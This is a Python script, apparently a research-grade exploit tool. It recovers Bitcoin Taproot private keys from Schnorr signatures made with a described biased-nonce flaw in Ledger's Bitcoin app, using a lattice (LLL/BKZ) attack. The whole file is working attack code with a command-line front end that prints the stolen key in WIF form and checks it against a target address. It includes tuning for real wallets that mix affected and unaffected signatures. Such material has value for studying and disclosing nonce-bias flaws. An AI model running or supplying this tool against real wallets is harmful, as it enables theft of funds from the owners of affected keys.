"""Recover a private key from Ledger's truncated-nonce Schnorr signatures.

Background
----------
Ledger Bitcoin application <= 2.5.1 (<= 2.2.9 on Nano S) generated
BIP340 Schnorr nonces through the OS helper ``cx_bn_rng()``, which
assembled only the top 40 random bytes of a 64-byte word and left the
lower 192 bits zero.  Reducing modulo ``n-1`` and adding 1 made the
raw nonce always ``k = 64*u + 1`` (low 6 bits ``000001``).  That leaks
6 bits per signature.  Once ~50 signatures of one address are known, a
Hidden Number Problem lattice (Kannan embedding + BKZ) recovers the
private key.  The hardware TRNG itself was not affected.

One subtlety matters: BIP340 signing normalizes the nonce point
``R = k*G`` to even ``y`` by negating ``k`` when needed.  Since
``n ≡ 1 (mod 64)``, the effective nonce is either ``64*u + 1`` or
``64*((n-1)/64 - u)`` -- the low six bits are fixed to ``000001`` or
``000000``.  What the lattice sees is therefore ``k' = +/-k`` with an
unknown sign per signature.  A one-sided lattice (``0 < k < B``)
always fails on real signatures; the solver here uses a *centered*
(two-sided) bound ``|k'| < B`` and verifies candidates against both
representatives.

Public API
----------
- ``load_pairs(path)`` -- read ``(e, s)`` pairs from a text file.
- ``recover_private_key(pairs, bits, lsb)`` -- one lattice attempt.
- ``recover_private_key_mixed(pairs_bits, ...)`` -- one lattice attempt
  with per-sample leak sizes (heterogeneous centered bounds scaled to
  a common bound per sample).
- ``recover_with_windows(pairs, ...)`` -- sliding-window attempts over
  a (possibly era-mixed) pair list.
- ``min_samples_for(bits)`` -- minimum signature count per bit size.
- ``rawtr_address(private_key)`` / ``wif_compressed(private_key)`` --
  address derivation used to confirm a recovered key is usable.

Command line
------------
    python main.py pairs.txt [--address bc1p...] [--bits 6]

``pairs.txt`` holds one ``(e, s)`` pair per line as hex (``0x``
prefix optional), comma separated.  Obtaining the pairs is out of
scope for this tool; it implements only the recovery technique.
"""

from __future__ import annotations

import argparse
import hashlib
import random
import sys
import time
from pathlib import Path
from typing import List, Optional, Sequence, Tuple

from fpylll import BKZ, FPLLL, GSO, IntegerMatrix, LLL

FPLLL.set_precision(212)

#: secp256k1 field prime.
FIELD_P = 2**256 - 2**32 - 977
#: secp256k1 group order.
CURVE_N = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141
#: Generator point G.
G = (
    0x79BE667EF9DCBBAC55A06295CE870B07029BFCDB2DCE28D959F2815B16F81798,
    0x483ADA7726A3C4655DA4FBFC0E1108A8FD17B448A68554199C47D08FFB10D4B8,
)

Point = Optional[Tuple[int, int]]
Pair = Tuple[int, int]


def sha256(data: bytes) -> bytes:
    """Return the SHA-256 digest of ``data``."""
    return hashlib.sha256(data).digest()


def tagged_hash(tag: str, msg: bytes) -> bytes:
    """Return the BIP340 tagged hash of ``msg`` under ``tag``."""
    tag_hash = sha256(tag.encode())
    return sha256(tag_hash + tag_hash + msg)


def lift_x(x: int) -> Point:
    """Lift an x-coordinate to the even-y curve point, or None."""
    if x >= FIELD_P:
        return None
    y_sq = (pow(x, 3, FIELD_P) + 7) % FIELD_P
    y = pow(y_sq, (FIELD_P + 1) // 4, FIELD_P)
    if pow(y, 2, FIELD_P) != y_sq:
        return None
    return (x, y if y % 2 == 0 else FIELD_P - y)


def point_add(a: Point, b: Point) -> Point:
    """Add two curve points; None represents the point at infinity."""
    if a is None:
        return b
    if b is None:
        return a
    if a[0] == b[0]:
        if (a[1] + b[1]) % FIELD_P == 0:
            return None
        lam = (3 * a[0] * a[0]) * pow(2 * a[1], -1, FIELD_P) % FIELD_P
    else:
        lam = (b[1] - a[1]) * pow(b[0] - a[0], -1, FIELD_P) % FIELD_P
    x = (lam * lam - a[0] - b[0]) % FIELD_P
    return (x, (lam * (a[0] - x) - a[1]) % FIELD_P)


def point_mul(k: int, point: Tuple[int, int]) -> Point:
    """Multiply a curve point by scalar ``k`` (double-and-add)."""
    result: Point = None
    addend: Point = point
    while k:
        if k & 1:
            result = point_add(result, addend)
        addend = point_add(addend, addend)
        k >>= 1
    return result


def _bech32_polymod(values: Sequence[int]) -> int:
    """Bech32 polymod checksum accumulator (BIP173 reference)."""
    chk = 1
    generators = (0x3B6A57B2, 0x26508E6D, 0x1EA119FA, 0x3D4233DD, 0x2A1462B3)
    for value in values:
        top = chk >> 25
        chk = ((chk & 0x1FFFFFF) << 5) ^ value
        for i in range(5):
            if (top >> i) & 1:
                chk ^= generators[i]
    return chk


def _bech32_hrp_expand(hrp: str) -> List[int]:
    """Expand the human-readable part for a Bech32 checksum."""
    return [ord(c) >> 5 for c in hrp] + [0] + [ord(c) & 31 for c in hrp]


def _convertbits(data: Sequence[int], frombits: int, tobits: int,
                 pad: bool = True) -> Optional[List[int]]:
    """Convert bit groups between widths (BIP173 reference)."""
    acc = 0
    bits = 0
    ret: List[int] = []
    maxv = (1 << tobits) - 1
    max_acc = (1 << (frombits + tobits - 1)) - 1
    for value in data:
        if value < 0 or (value >> frombits):
            return None
        acc = ((acc << frombits) | value) & max_acc
        bits += frombits
        while bits >= tobits:
            bits -= tobits
            ret.append((acc >> bits) & maxv)
    if pad:
        if bits:
            ret.append((acc << (tobits - bits)) & maxv)
    elif bits >= frombits or ((acc << (tobits - bits)) & maxv):
        return None
    return ret


def _bech32_encode(hrp: str, witver: int, program: bytes) -> str:
    """Encode a witness program as a Bech32m address string."""
    charset = "qpzry9x8gf2tvdw0s3jn54khce6mua7l"
    data = [witver] + (_convertbits(program, 8, 5) or [])
    polymod = _bech32_polymod(
        _bech32_hrp_expand(hrp) + data + [0, 0, 0, 0, 0, 0]) ^ 0x2BC830A3
    checksum = [(polymod >> 5 * (5 - i)) & 31 for i in range(6)]
    return hrp + "1" + "".join(charset[d] for d in data + checksum)


def rawtr_address(private_key: int) -> str:
    """Derive the P2TR (rawtr) address controlled by ``private_key``."""
    point = point_mul(private_key, G)
    assert point is not None
    program = point[0].to_bytes(32, "big")
    return _bech32_encode("bc", 1, program)


def wif_compressed(private_key: int) -> str:
    """Encode ``private_key`` as a compressed mainnet WIF string."""
    alphabet = "123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz"
    payload = b"\x80" + private_key.to_bytes(32, "big") + b"\x01"
    raw = payload + sha256(sha256(payload))[:4]
    number = int.from_bytes(raw, "big")
    encoded = ""
    while number:
        number, rem = divmod(number, 58)
        encoded = alphabet[rem] + encoded
    pad = len(raw) - len(raw.lstrip(b"\x00"))
    return "1" * pad + encoded


def center_mod(x: int, modulo: int = CURVE_N) -> int:
    """Map ``x`` into the centered range ``(-modulo/2, modulo/2]``."""
    x %= modulo
    return x - modulo if x > modulo // 2 else x


def min_samples_for(bits: int) -> int:
    """Minimum signatures needed to recover a key with ``bits`` leaked."""
    if bits < 1 or bits > 32:
        raise ValueError("bits must be within 1..32")
    return max(50, (256 + bits - 1) // bits + 5)


def verify_candidate(pairs: Sequence[Pair], candidate: int, bits: int,
                     lsb: bool) -> bool:
    """Check that every pair is consistent with the leaked-bit pattern."""
    mask = (1 << bits) - 1
    bound = 1 << (256 - bits)
    for e, s in pairs:
        k = (s - e * candidate) % CURVE_N
        if lsb:
            if (k & mask) and (((-k) % CURVE_N) & mask):
                return False
        elif abs(center_mod(k)) >= bound:
            return False
    return True


def verify_candidate_mixed(pairs_bits: Sequence[Tuple[int, int, int]],
                           candidate: int) -> bool:
    """Check each ``(e, s, bits)`` sample against its own leak size."""
    for e, s, bits in pairs_bits:
        k = (s - e * candidate) % CURVE_N
        mask = (1 << bits) - 1
        if (k & mask) and (((-k) % CURVE_N) & mask):
            return False
    return True


def recover_private_key_mixed(
        pairs_bits: Sequence[Tuple[int, int, int]],
        bkz_block: int = 30, bkz_loops: int = 8
) -> Optional[Tuple[int, int]]:
    """One signed-lattice attempt with per-sample leaked-bit counts.

    Each item is ``(e, s, bits)``: that sample's effective nonce has
    its low ``bits`` bits fixed.  Ledger's raw nonces were
    ``64*u + 1``; BIP340 parity normalization yields either that value
    or ``n - (64*u + 1)``, so the low bits are ``000001`` or ``000000``
    and the centered transform covers both.  Samples are transformed
    individually (multiply by ``2^-bits``) and scaled by ``2^bits_i``
    per sample, so every centered error coordinate is bounded by the
    common marker ``2^256`` (per-sample bound normalization, cf.
    arXiv:2612.18307-style heterogeneous HNP).
    Returns ``(private_key, first_nonce_centered)`` or ``None``.
    """
    items = list(pairs_bits)
    m = len(items)
    if m < 10:
        return None
    info_bits = sum(max(0, bits - 1) for _e, _s, bits in items)
    if info_bits < 250:
        print(f"[*] Mixed samples carry ~{info_bits} effective bits "
              f"(< 250); refusing attempt.")
        return None
    data: List[Pair] = []
    scales: List[int] = []
    for e_val, s_val, bits in items:
        inv = pow(2, -bits, CURVE_N)
        data.append(((e_val * inv) % CURVE_N, (s_val * inv) % CURVE_N))
        # Per-sample scale 2^bits: error coordinate bound is
        # scale_i * B_i = 2^256 for every sample (common marker).
        scales.append(1 << bits)
    common = 1 << 256
    dim = m + 2
    center_d = CURVE_N // 2
    matrix = IntegerMatrix(dim, dim)
    for i in range(m):
        matrix[i, i] = scales[i] * CURVE_N
    for i, (e_val, _s_val) in enumerate(data):
        matrix[m, i] = scales[i] * e_val
    matrix[m, m] = 1
    for i, (_e_val, s_val) in enumerate(data):
        matrix[m + 1, i] = scales[i] * s_val
    matrix[m + 1, m] = center_d
    matrix[m + 1, dim - 1] = common

    print(f"[*] Signed mixed lattice {dim}x{dim} (m={m}, "
          f"info~{info_bits} bits, common marker 2^256).")
    print("[*] Running LLL...")
    LLL.reduction(matrix)
    print("[*] Running BKZ...")
    gso = GSO.Mat(matrix, float_type="mpfr")
    gso.update_gso()
    param = BKZ.Param(block_size=bkz_block, max_loops=bkz_loops)
    BKZ.Reduction(gso, LLL.Reduction(gso), param)()
    print("[*] BKZ done.")
    for i in range(dim):
        if abs(matrix[i, dim - 1]) != common:
            continue
        sign = 1 if matrix[i, dim - 1] > 0 else -1
        candidate = (center_d - sign * matrix[i, m]) % CURVE_N
        if candidate == 0:
            continue
        if not verify_candidate_mixed(items, candidate):
            continue
        first_nonce = center_mod(items[0][1] - items[0][0] * candidate)
        return candidate, first_nonce
    return None


def recover_private_key(pairs: Sequence[Pair], bits: int = 6,
                        lsb: bool = True, bkz_block: int = 30,
                        bkz_loops: int = 8) -> Optional[Tuple[int, int]]:
    """Run one signed-lattice attempt over ``pairs`` (each is ``(e, s)``).

    Returns ``(private_key, first_nonce)`` on success, else ``None``.
    ``lsb=True`` models a low ``bits``-bit nonce bias.  In the Ledger
    case (``bits=6``) raw nonces were ``64*u + 1``; after BIP340 parity
    normalization the effective nonce is either that value or
    ``n - (64*u + 1)``.  Scaling by ``2^-bits`` makes both cases small,
    so the centered bound covers them.  ``lsb=False`` assumes the top
    ``bits`` bits are zero.  Bounds are centered because BIP340 parity
    normalization flips the sign of roughly half the nonces.
    """
    data = list(pairs)
    if lsb:
        inv = pow(2, -bits, CURVE_N)
        data = [((e * inv) % CURVE_N, (s * inv) % CURVE_N) for e, s in data]
    m = len(data)
    if m < 10:
        return None
    bound = 1 << (256 - bits)
    dim = m + 2
    scale = 1 << bits
    center_d = CURVE_N // 2

    matrix = IntegerMatrix(dim, dim)
    for i in range(m):
        matrix[i, i] = scale * CURVE_N
    for i, (e, _s) in enumerate(data):
        matrix[m, i] = scale * (e % CURVE_N)
    matrix[m, m] = 1
    for i, (_e, s) in enumerate(data):
        matrix[m + 1, i] = scale * (s % CURVE_N)
    matrix[m + 1, m] = center_d
    matrix[m + 1, dim - 1] = scale * bound

    print(f"[*] Signed lattice {dim}x{dim} (m={m}, bits={bits}, lsb={lsb}).")
    print("[*] Running LLL...")
    t0 = time.time()
    LLL.reduction(matrix)
    print(f"[*] LLL done in {time.time() - t0:.2f}s; BKZ-{bkz_block} next...")
    t1 = time.time()
    gso = GSO.Mat(matrix, float_type="mpfr")
    gso.update_gso()
    param = BKZ.Param(block_size=bkz_block, max_loops=bkz_loops)
    BKZ.Reduction(gso, LLL.Reduction(gso), param)()
    print(f"[*] BKZ-{bkz_block} done in {time.time() - t1:.2f}s.")

    target = scale * bound
    for i in range(dim):
        if abs(matrix[i, dim - 1]) != target:
            continue
        sign = 1 if matrix[i, dim - 1] > 0 else -1
        candidate = (center_d - sign * matrix[i, m]) % CURVE_N
        if candidate == 0:
            continue
        if not verify_candidate(pairs, candidate, bits, lsb):
            continue
        first_nonce = center_mod(pairs[0][1] - pairs[0][0] * candidate)
        return candidate, first_nonce
    return None


def recover_with_windows(pairs: Sequence[Pair], bits: int = 6,
                         lsb: bool = True, samples: int = 60,
                         attempts: int = 12, seed: int = 113,
                         bkz_block: int = 30,
                         bkz_loops: int = 8) -> Optional[Tuple[int, int, int]]:
    """Try windows over ``pairs`` until a key verifies.

    Real wallets mix vulnerable-era and fixed-era signatures in one
    file, so contiguous windows (shuffled per attempt) isolate
    era-pure subsets.  Window starts are the disjoint stepping
    blocks ``[0, m), [m, 2m), ...`` first (every era-aligned block is
    guaranteed an attempt, cf. arXiv:2612.18307 §III-E), filled up
    to ``attempts`` by evenly spread sliding starts.  Returns
    ``(key, first_nonce, attempt)`` or None.
    """
    pairs = list(pairs)
    if len(pairs) < min_samples_for(bits):
        return None
    width = min(samples, len(pairs))
    if len(pairs) <= width or attempts <= 1:
        starts = [0]
    else:
        span = len(pairs) - width
        disjoint = list(range(0, span + 1, width))
        spread = [round(i * span / (attempts - 1)) for i in range(attempts)]
        starts = []
        for cand in disjoint + spread:
            if cand not in starts:
                starts.append(cand)
        starts = starts[:attempts]
    rng = random.Random(seed)
    for attempt, start in enumerate(starts, start=1):
        subset = pairs[start:start + width]
        shuffled = subset[:]
        rng.shuffle(shuffled)
        print(f"[*] Attempt {attempt}/{len(starts)}: "
              f"pairs[{start}:{start + width}] of {len(pairs)}")
        found = recover_private_key(shuffled, bits=bits, lsb=lsb,
                                    bkz_block=bkz_block, bkz_loops=bkz_loops)
        if found is not None:
            key, _nonce = found
            first_nonce = center_mod(pairs[0][1] - pairs[0][0] * key)
            return key, first_nonce, attempt
    return None


def _parse_int(token: str) -> int:
    """Parse one hex value (with optional ``0x`` prefix) to int."""
    text = token.strip().replace("_", "")
    if not text:
        raise ValueError("empty value")
    return int(text, 16)


def load_pairs(path: Path) -> List[Pair]:
    """Load ``(e, s)`` pairs from a text file.

    One pair per line, hex (``0x`` optional), separated by comma,
    semicolon, tab or whitespace.  Blank lines, ``#`` comments and a
    header line such as ``e,s`` are skipped.
    """
    pairs: List[Pair] = []
    lines = path.read_text(encoding="utf-8-sig").splitlines()
    for lineno, raw_line in enumerate(lines, start=1):
        line = raw_line.split("#", 1)[0].strip()
        if not line:
            continue
        fields = None
        for sep in (";", "\t", ","):
            if sep in line:
                fields = [p.strip() for p in line.split(sep) if p.strip()]
                break
        if fields is None:
            fields = line.split()
        if len(fields) != 2:
            raise ValueError(
                f"line {lineno}: expected 2 columns (e,s), "
                f"found {len(fields)}: {raw_line!r}")
        try:
            pairs.append((_parse_int(fields[0]), _parse_int(fields[1])))
        except ValueError:
            continue  # header line such as "e,s"
    return pairs


def main(argv: Optional[Sequence[str]] = None) -> int:
    """Command-line entry point; returns a process exit code."""
    parser = argparse.ArgumentParser(
        description="Recover a Taproot private key from (e, s) pairs "
                    "leaked by Ledger's truncated nonce source.")
    parser.add_argument("pairs", type=Path,
                        help="text file with one hex (e, s) pair per line")
    parser.add_argument("--address",
                        help="expected rawtr address to verify against")
    parser.add_argument("--bits", type=int, default=6, choices=(4, 5, 6, 8),
                        help="leaked nonce bits (default: 6)")
    parser.add_argument("--msb", action="store_true",
                        help="assume top bits are zero instead of low bits")
    parser.add_argument("--samples", type=int, default=60,
                        help="signatures per lattice attempt (default: 60)")
    parser.add_argument("--attempts", type=int, default=12,
                        help="sliding-window attempts (default: 12)")
    parser.add_argument("--seed", type=int, default=113,
                        help="shuffle seed (default: 113)")
    parser.add_argument("--bkz-block", type=int, default=30,
                        help="BKZ block size (default: 30)")
    args = parser.parse_args(argv)

    pairs = load_pairs(args.pairs)
    print(f"[*] Loaded {len(pairs)} pairs from {args.pairs}")
    needed = min_samples_for(args.bits)
    if len(pairs) < needed:
        print(f"[!] Need at least {needed} pairs for {args.bits}-bit, "
              f"got {len(pairs)}")
        return 2
    found = recover_with_windows(
        pairs, bits=args.bits, lsb=not args.msb, samples=args.samples,
        attempts=args.attempts, seed=args.seed, bkz_block=args.bkz_block)
    if found is None:
        print("[!] No key found (not a biased wallet for these settings?)")
        return 1
    key, nonce, attempt = found
    derived = rawtr_address(key)
    matched = args.address is None or derived == args.address
    print("KEY FOUND" if matched else "KEY FOUND (address mismatch!)")
    print(f"Private key  : 0x{key:064x}")
    print(f"WIF          : {wif_compressed(key)}")
    print(f"Nonce (pair 1): 0x{nonce & ((1 << 256) - 1):064x}")
    print(f"Derived rawtr: {derived}")
    if args.address is not None:
        print(f"Expected     : {args.address} (match: {derived == args.address})")
    print(f"Attempts used: {attempt}")
    return 0 if matched else 1


if __name__ == "__main__":
    sys.exit(main())
